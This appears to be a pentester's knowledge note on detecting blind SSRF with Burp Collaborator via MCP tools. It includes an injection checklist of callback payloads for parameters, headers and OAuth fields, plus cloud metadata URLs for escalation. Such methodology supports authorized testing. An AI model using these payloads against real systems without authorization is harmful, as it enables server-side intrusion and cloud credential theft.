---
title: Blind SSRF testing via Burp Collaborator + MCP
slug: burp-mcp-collaborator-ssrf
tags: [ssrf, burp, collaborator, blind, oast, mcp]
date_learned: 2026-12-16
triggers:
  - blind ssrf
  - collaborator ssrf
  - burp mcp ssrf
  - oast ssrf
  - out-of-band ssrf
---

## What
Use Burp Collaborator (via MCP tools) to detect blind SSRF by injecting an
out-of-band callback domain into every URL-accepting parameter, header, and
body field, then polling for DNS/HTTP interactions after a delay.

## Mechanism (why it works)
Blind SSRF doesn't return the fetched content in the response — the server
makes the request silently. Burp Collaborator provides a unique subdomain per
payload. If the server fetches the URL, Collaborator records the DNS lookup
and/or HTTP request, proving server-side request forgery even when the response
gives no indication.

## When to use
- Any parameter that could accept a URL (logo, image, callback, webhook, redirect)
- Headers the server might follow (Referer, X-Forwarded-Host, Origin)
- POST body fields that accept URLs
- OAuth callback parameters (state, redirect_uri)
- When response-based SSRF testing shows no difference (blind scenario)

## Steps / Commands / Code
```python
# Step 1: Generate a unique Collaborator payload
payload = mcp__burp__generate_collaborator_payload()
# Returns: abc123xyz.oastify.com

# Step 2: Inject into every URL-accepting input
# Query params:
GET /page?logo=http://{payload}/ssrf-logo&url=http://{payload}&image=http://{payload}

# Headers:
X-Forwarded-Host: {payload}
Referer: http://{payload}/ssrf-referer

# POST body:
POST /endpoint
{"url": "http://{payload}/ssrf-post", "callback": "http://{payload}"}

# OAuth callback:
GET /auth/callback?code=test&state=http://{payload}

# Step 3: Wait 30-60 seconds (server-side fetches may be async/queued)

# Step 4: Poll for interactions
interactions = mcp__burp__get_collaborator_interactions()
# Returns: list of DNS lookups and HTTP requests to your payload domain

# Step 5: Analyze
# - DNS only = server resolved the domain (confirms SSRF, may be DNS-only)
# - HTTP hit = server made a full HTTP request (full SSRF confirmed)
# - Zero interactions = no SSRF (server ignores URL inputs)
```

### Full injection checklist
```
# URL-like query params:
?url=http://COLLAB&redirect=http://COLLAB&image=http://COLLAB
?logo=http://COLLAB/ssrf-logo&avatar=http://COLLAB/ssrf-avatar
?callback=http://COLLAB&webhook=http://COLLAB&feed=http://COLLAB

# Headers:
X-Forwarded-Host: COLLAB
Referer: http://COLLAB/ssrf-referer
Origin: http://COLLAB

# POST body (JSON):
{"url":"http://COLLAB","image_url":"http://COLLAB"}

# OAuth/auth endpoints:
/auth/callback?state=http://COLLAB
/auth/callback?redirect_uri=http://COLLAB
```

## Gotchas & detection/OPSEC notes
- **Single payload per test**: use one Collaborator domain per engagement, but
  add path suffixes (`/ssrf-logo`, `/ssrf-post`) to identify which injection
  point triggered the callback.
- **Timing**: some servers fetch URLs asynchronously (queued jobs, cron). Poll
  Collaborator multiple times over several minutes, not just once.
- **CSRF on POST endpoints**: Laravel (and similar frameworks) block POST
  requests without valid CSRF tokens. SSRF via POST body may be blocked by
  CSRF before the URL is ever processed. Test GET params and headers first.
- **Collaborator DNS vs HTTP**: a DNS-only hit means the server resolved the
  domain but may not have made a full HTTP request (e.g., DNS prefetch, email
  MX lookup). Full SSRF requires an HTTP interaction.
- **Cloud metadata escalation**: if SSRF is confirmed, test internal targets:
  `http://169.254.169.254/latest/meta-data/` (AWS), `http://metadata.google.internal/`
  (GCP), `http://169.254.169.254/metadata/instance` (Azure).

## Related
- [[cf-waf-behavior-map]]
- [[laravel-csrf-injection-barrier]]
